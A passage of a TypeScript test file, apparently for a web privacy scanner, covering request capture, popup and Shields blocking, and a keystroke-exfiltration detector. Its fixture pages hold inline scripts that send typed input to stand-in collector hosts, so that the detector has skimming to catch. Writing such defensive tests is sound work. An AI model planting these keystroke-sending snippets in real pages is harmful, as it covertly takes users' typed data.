  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const visit = await scanSiteWithMeasurement(
      { url: "http://www.popup-origin.com/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"), resolveCnameChain: async () => [] }
    );
    const { result, measurement } = visit;
    assert.ok(measurement);
    assert.deepEqual(reachedPopup, []);
    const passivePhase = measurement.measurement.phases.find((phase) => phase.kind === "passive-load");
    assert.ok(passivePhase);
    assert.ok(measurement.measurement.qualityFacts.captureLoss.some((loss) =>
      loss.family === "requests" && loss.kind === "dropped" && loss.phaseId === passivePhase.phaseId
    ));
    assert.equal(result.warnings.filter((warning) => warning === AUXILIARY_PAGE_REQUESTS_BLOCKED_WARNING).length, 1);

    const { r2, v1, v1Report } = bothWireDisplayFacts(visit);
    assert.equal(v1Report.warnings.includes(AUXILIARY_PAGE_REQUESTS_BLOCKED_WARNING), true);
    assert.ok(v1Report.requests.some((request) => request.thirdParty), "the fixture must record third-party traffic");
    assert.equal(r2.evidence.requests.state, "censored");
    assert.equal(v1.evidence.requests.state, "censored");
    assert.equal(runInCorpusDistributionPopulation(v1.run), false);
    // The line is request loss alone: the popup never ran, so the page's own
    // cookies, storage and fingerprinting stand.
    for (const family of ["cookies", "storage", "fingerprinting"] as const) {
      assert.equal(v1.evidence[family].state, "complete", family);
    }
    assertV1WithholdsEachClaimR2Withholds(r2, v1);
    assert.equal(r2.claims["third-party-services"].allowed, false);

    // Only while requests are measured: a window the policy page opens later
    // is blocked too, but costs neither wire any coverage.
    const policyVisit = await scanSiteWithMeasurement(
      { url: "http://www.policy-popup.com/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"), resolveCnameChain: async () => [] }
    );
    assert.ok(policyVisit.measurement);
    assert.deepEqual(policyOpened, ["/opened?yes"], "the policy page must open its window");
    assert.deepEqual(reachedPopup, []);
    assert.equal(policyVisit.result.warnings.includes(AUXILIARY_PAGE_REQUESTS_BLOCKED_WARNING), false);
    assert.equal(
      policyVisit.measurement.measurement.qualityFacts.captureLoss.some((loss) => loss.family === "requests"),
      false
    );
    assert.equal(bothWireDisplayFacts(policyVisit).v1.evidence.requests.state, "complete");
  } finally {
    if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a page's own workers, frames and beacons never reach the auxiliary-page route", { timeout: 60_000 }, async () => {
  // The auxiliary-page line says the page opened a window, which is true only
  // if nothing else the page does reaches the context route. Service workers
  // are blocked; every other request path of the page itself must stay on the
  // page route, with GPC and its worker instrumentation on and off.
  const reached: string[] = [];
  const upstream = createServer((request, response) => {
    reached.push(request.url ?? "");
    if (request.url === "/worker.js") {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end("fetch('/from-worker').catch(() => undefined); importScripts('/imported.js');");
      return;
    }
    if (request.url === "/shared.js" || request.url === "/imported.js") {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end("void 0;");
      return;
    }
    if (request.url === "/frame") {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end("<!doctype html><title>Frame</title><script>fetch('/from-frame').catch(() => undefined);</script>");
      return;
    }
    if (request.url !== "/") {
      response.writeHead(204);
      response.end();
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Own requests origin</title>
      <link rel="prefetch" href="/prefetched">
      <link rel="preload" as="script" href="/preloaded.js">
      <iframe src="/frame"></iframe>
      <script>
        new Worker("/worker.js");
        new SharedWorker("/shared.js");
        navigator.sendBeacon("/beacon");
        fetch("/keepalive", { method: "POST", keepalive: true, body: "x" }).catch(() => undefined);
      </script>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  try {
    for (const gpcEnabled of [true, false]) {
      reached.length = 0;
      const { result, measurement } = await scanSiteWithMeasurement(
        { url: "http://www.own-requests.com/", device: "desktop", gpcEnabled, consentMode: "observe" },
        { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined,
          resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
          connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"), resolveCnameChain: async () => [] }
      );
      assert.ok(measurement);
      const label = `gpc ${gpcEnabled ? "on" : "off"}`;
      // Each path ran, so its request had a route to go through.
      for (const path of ["/from-worker", "/imported.js", "/shared.js", "/frame", "/from-frame", "/beacon", "/keepalive", "/prefetched", "/preloaded.js"]) {
        assert.ok(reached.includes(path), `${label}: ${path}`);
      }
      assert.equal(result.warnings.includes(AUXILIARY_PAGE_REQUESTS_BLOCKED_WARNING), false, label);
      // The context route attributes each loss to the phase it arrived in. A
      // worker the GPC instrumentation could not verify is its own request
      // loss, with its own line, recorded without a phase.
      assert.deepEqual(
        measurement.measurement.qualityFacts.captureLoss.filter((loss) =>
          loss.family === "requests" && loss.kind === "dropped" && loss.phaseId !== null
        ),
        [],
        label
      );
    }
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a visit with too little time left for the input probe withholds the keystroke claim on v1 as on r2", { timeout: 30_000 }, async () => {
  // The scan skips the probe for lack of time before it starts, so the probe
  // adds no line of its own. r2 records the detector as skipped; v1 used to
  // publish the keystroke absence over a probe that never ran.
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html><title>Probe budget fixture</title><input id="field">`);
  });
  await new Promise<void>(resolve => upstream.listen(0, "127.0.0.1", resolve));
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const visit = await scanSiteWithMeasurement(
      { url: "http://probe-budget.example.com/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"), resolveCnameChain: async () => [],
        keystrokeProbeMinBudgetMsForTests: Number.MAX_SAFE_INTEGER }
    );
    const { result, measurement } = visit;
    assert.ok(measurement);
    assert.deepEqual(measurement.measurement.detectors["keystroke-exfiltration"], {
      version: measurement.measurement.detectors["keystroke-exfiltration"].version,
      status: "skipped",
      reason: "budget-unavailable"
    });
    assert.equal(measurement.measurement.phases.some(phase => phase.kind === "active-probe"), false);
    assert.ok(result.warnings.every(warning => !warning.includes("typed a synthetic test value")));
    assert.equal(result.warnings.filter(warning => warning === KEYSTROKE_PROBE_TEST_INCOMPLETE_WARNING).length, 1);

    const r2Claim = buildReportFacts(
      viewFromV2(
        toPublicScanReportR2(
          buildRuntimeScanReportV2R2(visit, "public-api", {
            SITE_BEHAVIOR_LAB_BUILD_COMMIT: "a".repeat(40)
          } as NodeJS.ProcessEnv)
        ),
        2
      )
    ).display.claims["keystroke-exfiltration"];
    assert.equal(r2Claim.allowed, false);
    const v1Facts = buildReportFacts(viewFromV1Report(redactScanResultV1(result).report)).display;
    assert.equal(v1Facts.claims["keystroke-exfiltration"].allowed, false);
    assert.deepEqual(v1Facts.claims["keystroke-exfiltration"].blockers, ["family-censored"]);
    // Nothing was stopped or lost from the log, so the request family stands.
    assert.equal(v1Facts.evidence.requests.state, "complete");
  } finally {
    if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    await closeSharedBrowserForTests();
    await new Promise<void>(resolve => upstream.close(() => resolve()));
  }
});

test("a child-frame navigation the input probe aborts leaves the request log and the probe's capture", { timeout: 30_000 }, async () => {
  // Playwright's request event fires before the route callback, so the probe's
  // navigation block used to find the request already in the recorder and in
  // the probe's own capture. Aborting a child frame leaves the page on the
  // subject, so the row survived: a third-party document that never loaded,
  // and a keystroke detection naming a host that never received anything. The
  // image beacon is the control: it really leaves, so it must stay a leak.
  const paths: string[] = [];
  const upstream = createServer((request, response) => {
    paths.push(request.url ?? "");
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html><title>Probe frame fixture</title>
      <input id="field"><iframe id="frame" src="about:blank"></iframe>
      <script>field.addEventListener('blur', () => {
        frame.src = 'http://example.com/collect?v=' + encodeURIComponent(field.value);
        new Image().src = 'http://example.net/beacon?v=' + encodeURIComponent(field.value);
      });</script>`);
  });
  await new Promise<void>(resolve => upstream.listen(0, "127.0.0.1", resolve));
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  try {
    const { result, measurement } = await scanSiteWithMeasurement(
      { url: "http://probe-frame.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"), resolveCnameChain: async () => [] }
    );
    assert.ok(measurement);
    assert.ok(paths.some(path => path.startsWith("/beacon")), "the control beacon must have left");
    assert.ok(paths.every(path => !path.startsWith("/collect")), "the aborted frame navigation must never reach the network");
    const activePhase = measurement.measurement.phases.find(phase => phase.kind === "active-probe");
    assert.ok(activePhase);
    assert.ok(measurement.measurement.qualityFacts.captureLoss.some(loss =>
      loss.family === "requests" && loss.kind === "dropped" && loss.phaseId === activePhase.phaseId
    ));
    assert.deepEqual(result.requests.filter(request => request.domain === "example.com"), []);
    assert.deepEqual(measurement.evidence.requests.filter(request => request.domain === "example.com"), []);
    const keystroke = result.fingerprintDetections?.find(detection => detection.kind === "keystroke-exfiltration");
    assert.ok(keystroke && keystroke.kind === "keystroke-exfiltration");
    assert.deepEqual(keystroke.evidence.recipients, ["example.net"]);
    assert.ok(result.warnings.every(warning => !warning.includes("left the recorded site before or during the active input probe")));
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>(resolve => upstream.close(() => resolve()));
  }
});

/**
 * Scan a page whose search field sends every keystroke to `collector` at a
 * path the Brave lists block, and count what the collector received. Every
 * connection goes to the local fixture through the scan proxy's test seam;
 * `refusedHost` is a host the route guard's public-address check refuses, and
 * `collectorCheckMs` holds that check for the collector's host that long, as
 * a slow lookup would, before the route reaches the Shields engine.
 */
async function scanTypedValueSink(options: {
  collector: string;
  shieldsBlockingEnabled: boolean;
  refusedHost?: string;
  collectorCheckMs?: number;
}) {
  const received = { all: 0, sentinel: 0 };
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    if (host === options.collector) {
      received.all += 1;
      if (/sblcanary/i.test(request.url ?? "")) received.sentinel += 1;
      response.writeHead(204, { "access-control-allow-origin": "*" });
      response.end();
      return;
    }
    if ((request.url ?? "").startsWith("/favicon")) {
      response.writeHead(404);
      response.end();
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Input fixture</title></head><body>
      <label>Search <input id="q" type="text" name="q"></label>
      <script>
        document.getElementById("q").addEventListener("input", (event) => {
          fetch("http://${options.collector}/collect?v=1&q=" + encodeURIComponent(event.target.value), { mode: "no-cors" })
            .catch(() => {});
        });
      </script></body></html>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const visit = await scanSiteWithMeasurement(
      { url: "http://input-sink-fixture.com/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async (url) => {
          if (url.hostname === options.refusedHost) throw new Error("synthetic non-public address");
          if (url.hostname === options.collector && options.collectorCheckMs) {
            await new Promise<void>((resolve) => setTimeout(resolve, options.collectorCheckMs));
          }
        },
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => [],
        shieldsBlockingEnabled: options.shieldsBlockingEnabled
      }
    );
    const r2 = toPublicScanReportR2(
      buildRuntimeScanReportV2R2(visit, "public-api", { SITE_BEHAVIOR_LAB_BUILD_COMMIT: "a".repeat(40) } as NodeJS.ProcessEnv)
    );
    const v1Report = redactScanResultV1(visit.result).report;
    const recipients = (detections: ReadonlyArray<{ readonly kind: string }> | undefined): string[] | null => {
      const detection = detections?.find((entry) => entry.kind === "keystroke-exfiltration") as
        | { readonly evidence: { readonly recipients: readonly string[] } }
        | undefined;
      return detection ? [...detection.evidence.recipients] : null;
    };
    return {
      visit,
      received,
      r2Detector: r2.run.detectors["keystroke-exfiltration"],
      recipients: {
        v1: recipients(visit.result.fingerprintDetections),
        v1Report: recipients(v1Report.fingerprintDetections),
        staged: recipients(visit.measurement.evidence.fingerprintDetections),
        r2: recipients(r2.run.evidence.fingerprintDetections)
      }
    };
  } finally {
    if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
}

test("a typed value the Shields engine stops names no recipient on either wire, and the visit without blocking still names it", { timeout: 90_000 }, async () => {
  // synthetic-sentinel@5 matched what the page's request event handed it,
  // before the route decided, and never read which requests the Shields
  // engine then aborted. The block simulation named a recipient that received
  // nothing, so the comparison showed no change where blocking stopped the
  // value.
  const collector = "keystroke-collector.com";
  const baseline = await scanTypedValueSink({ collector, shieldsBlockingEnabled: false });
  const variant = await scanTypedValueSink({ collector, shieldsBlockingEnabled: true });

  // The lists match the collector's URL: the visit without blocking marks every
  // row to it, and the collector received the typed value.
  const baselineRows = baseline.visit.result.requests.filter((request) => request.domain === collector);
  assert.ok(baselineRows.length > 0);
  assert.equal(baselineRows.every((request) => request.blockedByShields === true), true);
  assert.ok(baseline.received.sentinel > 0, "without blocking the typed value reached the collector");
  for (const wire of ["v1", "v1Report", "staged", "r2"] as const) {
    assert.deepEqual(baseline.recipients[wire], [collector], `without blocking, ${wire} names the collector`);
  }
  assert.equal(baseline.r2Detector.status, "complete");

  // With blocking, the engine stopped every request: the collector received
  // none, no wire names it, and the probe finished.
  assert.deepEqual(variant.received, { all: 0, sentinel: 0 });
  assert.deepEqual(variant.visit.result.requests.filter((request) => request.domain === collector), []);
  for (const wire of ["v1", "v1Report", "staged", "r2"] as const) {
    assert.equal(variant.recipients[wire], null, `with blocking, ${wire} carries no input detection`);
  }
  assert.equal(variant.r2Detector.status, "complete");
  assert.deepEqual(
    variant.visit.measurement.measurement.detectors["keystroke-exfiltration"],
    { version: DETECTOR_VERSIONS["keystroke-exfiltration"], status: "complete", phaseId: 1 }
  );

  // The comparison shows the change blocking made.
  const comparison = createShieldsComparisonReport(baseline.visit.result, variant.visit.result, { executedFirst: "baseline" });
  assert.equal(
    comparison.diff.removedFingerprinting.some((change) => change.kind === "keystroke-exfiltration"),
    true
  );
});

test("a typed value the Shields engine stops after a slow host check names no recipient", { timeout: 90_000 }, async () => {
  // The route reaches the Shields engine only after the guard's public-host
  // check, which here outlasts the probe's wait after typing. The probe must
  // wait for the route's decisions before it matches, or it names a recipient
  // whose every request was then aborted.
  const collector = "slow-check-collector.com";
  const variant = await scanTypedValueSink({ collector, shieldsBlockingEnabled: true, collectorCheckMs: 8_000 });
  assert.deepEqual(variant.received, { all: 0, sentinel: 0 });
  for (const wire of ["v1", "v1Report", "staged", "r2"] as const) {
    assert.equal(variant.recipients[wire], null, `${wire} carries no input detection`);
  }
  assert.equal(variant.r2Detector.status, "complete");
});

test("a typed value the route guard refuses still names its recipient, never a complete finding that it stayed", { timeout: 60_000 }, async () => {
  // The guard runs before the Shields engine, so this request, which the lists
  // also match, is the scanner's own abort. No loss leaves the input claim
  // incomplete for it, so dropping it as the Shields aborts are dropped would
  // publish the page sending the value as a complete finding that it did not.
  const refused = "refused-collector.com";
  const visit = await scanTypedValueSink({ collector: refused, shieldsBlockingEnabled: true, refusedHost: refused });
  assert.deepEqual(visit.received, { all: 0, sentinel: 0 }, "the guard refused the connection");
  assert.equal(
    visit.visit.result.warnings.some((warning) => warning.startsWith("Blocked a request that could not be verified as public")),
    true
  );
  for (const wire of ["v1", "v1Report", "staged", "r2"] as const) {
    assert.deepEqual(visit.recipients[wire], [refused], `${wire} names the host the page sent the value to`);
  }
  assert.equal(visit.r2Detector.status, "complete");
});

/**
 * Run the probe over one fake text field whose typing emits the requests
 * `requestsFor` builds from the typed value, and return its outcome and the
 * warnings it added. `accepted: false` makes the field refuse the value,
 * `fieldType` reports another field type (one the probe does not type into
 * is left untested), `started` moves the scan's start (0 leaves no budget),
 * `afterType` runs once typing has emitted its requests, and `duringWait`
 * runs in place of the post-typing wait. Either hook can move the page off
 * the subject by assigning `location.url`. `candidates` sets how many fields
 * the lookup finds (default 1), `beforeTyping` lists requests the page emits
 * during that lookup, before any keystroke, and `typeThrows` makes typing
 * throw once its requests are out.
 */
async function probeWithTypedRequests(
  requestsFor: (value: string) => unknown[],
  options: {
    accepted?: boolean;
    fieldType?: string;
    started?: number;
    candidates?: number;
    beforeTyping?: readonly unknown[];
    typeThrows?: boolean;
    afterType?: (lifecycle: KeystrokeProbeLifecycle, location: { url: string }) => void;
    duringWait?: (location: { url: string }, lifecycle: KeystrokeProbeLifecycle) => void;
  } = {}
) {
  const location = { url: "https://www.example.com/form" };
  const listeners = new Set<(request: unknown) => void>();
  const handle = {
    async isVisible() {
      return true;
    },
    async evaluate<Arg>(callback: (element: HTMLElement, arg: Arg) => unknown, arg: Arg) {
      const element = {
        tagName: "INPUT",
        isContentEditable: false,
        getAttribute: () => "text",
        blur: () => true
      } as unknown as HTMLElement;
      Object.defineProperty(globalThis, "probe-navigation-collector", {
        configurable: true,
        value: {
          fieldType: () => options.fieldType ?? "text",
          focusForProbe: () => true,
          sentinelPresent: () => options.accepted ?? true,
          blur: () => true
        }
      });
      try {
        return callback(element, arg);
      } finally {
        Reflect.deleteProperty(globalThis, "probe-navigation-collector");
      }
    },
    async focus() {},
    async type(value: string) {
      for (const request of requestsFor(value)) {
        for (const listener of listeners) listener(request);
      }
      options.afterType?.(lifecycle, location);
      if (options.typeThrows) throw new Error("element detached mid-type");
    },
    async dispose() {}
  };
  const page = {
    url: () => location.url,
    on: (_event: string, listener: (request: unknown) => void) => {
      listeners.add(listener);
    },
    off: (_event: string, listener: (request: unknown) => void) => {
      listeners.delete(listener);
    },
    async waitForTimeout() {
      options.duringWait?.(location, lifecycle);
    },
    locator: () => ({
      count: async () => {
        for (const request of options.beforeTyping ?? []) {
          for (const listener of listeners) listener(request);
        }
        return options.candidates ?? 1;
      },
      nth: () => ({
        async elementHandle() {
          return handle;
        }
      })
    })
  };
  const lifecycle: KeystrokeProbeLifecycle = {
    cancelled: false,
    typedFieldCount: 0,
    stopCapture: () => undefined
  };

  const warnings = new ScanWarningCollector();
  const outcome = await probeKeystrokeExfiltration(
    page as unknown as Parameters<typeof probeKeystrokeExfiltration>[0],
    "https://www.example.com/form",
    "www.example.com",
    options.started ?? Date.now(),
    warnings,
    "probe-navigation-collector",
    lifecycle
  );
  assert.equal(listeners.size, 0, "the probe must retire its request listener");
  return { outcome, warnings: warnings.list };
}

const probeRequestUnreadLines = (warnings: readonly string[]) =>
  warnings.filter((warning) => warning === KEYSTROKE_PROBE_REQUEST_UNREAD_WARNING).length;
const probeTestIncompleteLines = (warnings: readonly string[]) =>
  warnings.filter((warning) => warning === KEYSTROKE_PROBE_TEST_INCOMPLETE_WARNING).length;

test("the probe's capture skips the navigations its route aborts and keeps everything else", async () => {
  // The page route aborts a navigation's first hop while the probe runs, and
  // never sees a redirect hop (Playwright routes only the first URL), so the
  // capture must skip exactly the first hops: a hop the route never saw was
  // sent and stays evidence. The stopped first hop was carrying the value to a
  // third party, so the probe cannot publish a complete result either.
  const { outcome, warnings } = await probeWithTypedRequests((value) => [
    {
      url: () => `https://nav-collector.example/frame?q=${value}`,
      postData: () => null,
      isNavigationRequest: () => true,
      redirectedFrom: () => null
    },
    {
      url: () => `https://hop-collector.example/landing?q=${value}`,
      postData: () => null,
      isNavigationRequest: () => true,
      redirectedFrom: () => ({ url: () => "https://www.example.com/earlier" })
    },
    {
      url: () => `https://beacon.example/collect?v=${value}`,
      postData: () => null,
      isNavigationRequest: () => false,
      redirectedFrom: () => null
    }
  ]);

  assert.ok(outcome.status === "partial");
  assert.equal(outcome.reason, "scan-failed");
  assert.equal("captureLossCount" in outcome, false);
  assert.ok(outcome.detection && outcome.detection.kind === "keystroke-exfiltration");
  assert.deepEqual(outcome.detection.evidence.recipients, ["beacon.example", "hop-collector.example"]);
  // v1 has no detector ledger: this line is its only record of the stop.
  assert.equal(probeRequestUnreadLines(warnings), 1);
});

test("a stopped navigation that cannot carry the value to a third party leaves the probe complete", async () => {
  // Search-as-you-type navigating the page itself, and an ad frame rotating
  // during the wait, are stopped too. Neither could hand the value to a third
  // party, so neither may censor the probe.
  const { outcome, warnings } = await probeWithTypedRequests((value) => [
    {
      url: () => `https://www.example.com/search?q=${value}`,
      postData: () => null,
      isNavigationRequest: () => true,
      redirectedFrom: () => null
    },
    {
      url: () => "https://ads.example/rotate?slot=2",
      postData: () => null,
      isNavigationRequest: () => true,
      redirectedFrom: () => null
    },
    {
      url: () => `https://beacon.example/collect?v=${value}`,
      postData: () => null,
      isNavigationRequest: () => false,
      redirectedFrom: () => null
    }
  ]);

  assert.equal(outcome.status, "complete");
  assert.ok(outcome.detection && outcome.detection.kind === "keystroke-exfiltration");
  assert.deepEqual(outcome.detection.evidence.recipients, ["beacon.example"]);
  assert.equal(probeRequestUnreadLines(warnings), 0);
});

test("the probe discloses a request it could not read in full, and a test it could not complete, each with its own line", async () => {
  // An unreadable body is the pre-existing scan-failed path of the same
  // family: the request may have carried the value and the probe cannot say.
  // r2 leaves the detector partial; v1 gets the fixed line.
  const unreadable = await probeWithTypedRequests(() => [
    {
      url: () => "https://beacon.example/collect",
      postData: () => {
        throw new Error("unreadable body");
      },
      isNavigationRequest: () => false,
      redirectedFrom: () => null
    }
  ]);
  assert.ok(unreadable.outcome.status === "partial");
  assert.equal(unreadable.outcome.reason, "scan-failed");
  assert.equal(probeRequestUnreadLines(unreadable.warnings), 1);
  assert.equal(probeTestIncompleteLines(unreadable.warnings), 0);

  // A body cut at the capture bound is r2's evidence-cap-reached. The rest of
  // it may have carried the value, so the probe could not read it in full.
  const truncated = await probeWithTypedRequests(() => [
    {
      url: () => "https://beacon.example/collect",
      postData: () => "x".repeat(MAX_CAPTURED_BODY_CHARS + 1),
      isNavigationRequest: () => false,
      redirectedFrom: () => null
    }
  ]);
  assert.ok(truncated.outcome.status === "partial");
  assert.equal(truncated.outcome.reason, "evidence-cap-reached");
  assert.equal(probeRequestUnreadLines(truncated.warnings), 1);
  assert.equal(probeTestIncompleteLines(truncated.warnings), 0);

  // A field that refused the value is scan-failed too, but nothing that may
  // have carried it went unread: the test itself is what did not complete.
  const refused = await probeWithTypedRequests(() => [], { accepted: false });
  assert.ok(refused.outcome.status === "partial");
  assert.equal(refused.outcome.reason, "scan-failed");
  assert.equal(probeRequestUnreadLines(refused.warnings), 0);
  assert.equal(probeTestIncompleteLines(refused.warnings), 1);

  // So is a field the probe does not type into, left untested.
  const untested = await probeWithTypedRequests(() => [], { fieldType: "number" });
  assert.ok(untested.outcome.status === "partial");
  assert.equal(untested.outcome.reason, "evidence-cap-reached");
  assert.equal(probeRequestUnreadLines(untested.warnings), 0);
  assert.equal(probeTestIncompleteLines(untested.warnings), 1);

  // Once the scan-level deadline has cancelled the probe, its warnings are
  // frozen and the incomplete-probe line speaks for it.
  const cancelled = await probeWithTypedRequests(
    (value) => [
      {
        url: () => `https://nav-collector.example/frame?q=${value}`,
        postData: () => null,
        isNavigationRequest: () => true,
        redirectedFrom: () => null
      }
    ],
    {
      afterType: (lifecycle) => {
        lifecycle.cancelled = true;
      }
    }
  );
  assert.ok(cancelled.outcome.status === "partial");
  assert.equal(cancelled.outcome.reason, "budget-unavailable");
  assert.equal(probeRequestUnreadLines(cancelled.warnings), 0);
  assert.equal(probeTestIncompleteLines(cancelled.warnings), 0);

  // A wait that rejects once the deadline has cancelled the probe adds
  // nothing either: the scan-level handler has already frozen the report's
  // warnings with the incomplete-probe line.
  const cancelledThrow = await probeWithTypedRequests(() => [], {
    duringWait: (_location, lifecycle) => {
      lifecycle.cancelled = true;
      throw new Error("target closed");
    }
  });
  assert.equal(cancelledThrow.outcome.status, "failed");
  assert.deepEqual(cancelledThrow.warnings, []);
});

test("the probe discloses a request it could not read on every exit, not only on completion", async () => {
  // The line is added where the capture closes, so each early return below
  // carries it too. r2 withholds the keystroke claim on every one of these
  // exits; emitted only on a completed probe, v1 published the absence here.
  const unreadableBeacon = {
    url: () => "https://beacon.example/collect",
    postData: () => {
      throw new Error("unreadable body");
    },
    isNavigationRequest: () => false,
    redirectedFrom: () => null
  };
  const carryingNavigation = (value: string) => ({
    url: () => `https://nav-collector.example/frame?q=${value}`,
    postData: () => null,
    isNavigationRequest: () => true,
    redirectedFrom: () => null
  });
  const readableBeacon = (value: string) => ({
    url: () => `https://beacon.example/collect?v=${value}`,
    postData: () => null,
    isNavigationRequest: () => false,
    redirectedFrom: () => null
  });
  const leaveSubject = (location: { url: string }) => {
    location.url = "https://account.example.net/login";
  };

  // No field kept the value, so the probe returns before its wait.
  const noFieldTyped = await probeWithTypedRequests(() => [unreadableBeacon], { accepted: false });
  assert.ok(noFieldTyped.outcome.status === "partial");
  assert.equal(noFieldTyped.outcome.reason, "scan-failed");
  assert.equal(probeRequestUnreadLines(noFieldTyped.warnings), 1);

  // The page left the subject after the probe stopped a navigation carrying
  // the value: once while typing, once during the wait.
  for (const [label, options] of [
    ["while typing", { afterType: (_lifecycle: KeystrokeProbeLifecycle, location: { url: string }) => leaveSubject(location) }],
    ["during the wait", { duringWait: leaveSubject }]
  ] as const) {
    const lost = await probeWithTypedRequests((value) => [carryingNavigation(value)], options);
    assert.ok(lost.outcome.status === "partial", label);
    assert.equal(lost.outcome.reason, "load-failed", label);
    assert.equal("subjectLost" in lost.outcome && lost.outcome.subjectLost, true, label);
    assert.equal(probeRequestUnreadLines(lost.warnings), 1, label);
  }

  // The probe's own work threw after typing.
  const threw = await probeWithTypedRequests(() => [unreadableBeacon], {
    duringWait: () => {
      throw new Error("target closed");
    }
  });
  assert.equal(threw.outcome.status, "failed");
  assert.equal(threw.outcome.reason, "scan-failed");
  assert.equal(probeRequestUnreadLines(threw.warnings), 1);
  assert.equal(probeTestIncompleteLines(threw.warnings), 1);

  // Losing the subject is not itself this line's cause.
  const lostReadable = await probeWithTypedRequests((value) => [readableBeacon(value)], {
    afterType: (_lifecycle, location) => leaveSubject(location)
  });
  assert.ok(lostReadable.outcome.status === "partial");
  assert.equal(lostReadable.outcome.reason, "load-failed");
  assert.equal(probeRequestUnreadLines(lostReadable.warnings), 0);
});

{
  // Nothing the page sent before the first keystroke can carry a value the
  // page has never seen, so the unread-request line ("requests that may have
  // carried its test value") is false for a request lost there. r2 still ends
  // the detector partial for the loss, so v1 keeps a keystroke-scoped line:
  // the incomplete-test line, worded to hold when nothing was typed. A request
  // lost once a keystroke was dispatched may have carried the value, whether
  // the field then kept it, refused it, or the typing call threw.
  const beacon = (overrides: Record<string, unknown> = {}) => ({
    url: () => "https://beacon.example/collect",
    postData: () => null,
    isNavigationRequest: () => false,
    redirectedFrom: () => null,
    ...overrides
  });
  const longUrl = beacon({ url: () => `https://beacon.example/${"a".repeat(MAX_RECORDED_REQUEST_URL_CHARS)}` });
  const unreadable = beacon({ postData: () => { throw new Error("unreadable body"); } });
  const typedDisclosures = (warnings: readonly string[]) =>
    warnings.filter((warning) => warning.includes("typed a synthetic test value")).length;
  const cases: {
    label: string;
    typing: () => unknown[];
    options: Parameters<typeof probeWithTypedRequests>[1];
    reason: string;
    typed: number;
    unread: number;
    testIncomplete: number;
  }[] = [
    // No keystroke was ever dispatched.
    { label: "a URL past the capture bound and no fields", typing: () => [], options: { candidates: 0, beforeTyping: [longUrl] },
      reason: "evidence-cap-reached", typed: 0, unread: 0, testIncomplete: 1 },
    { label: "an unreadable body and no fields", typing: () => [], options: { candidates: 0, beforeTyping: [unreadable] },
      reason: "scan-failed", typed: 0, unread: 0, testIncomplete: 1 },
    { label: "a body past the capture bound and no fields", typing: () => [],
      options: { candidates: 0, beforeTyping: [beacon({ postData: () => "x".repeat(MAX_CAPTURED_BODY_CHARS + 1) })] },
      reason: "evidence-cap-reached", typed: 0, unread: 0, testIncomplete: 1 },
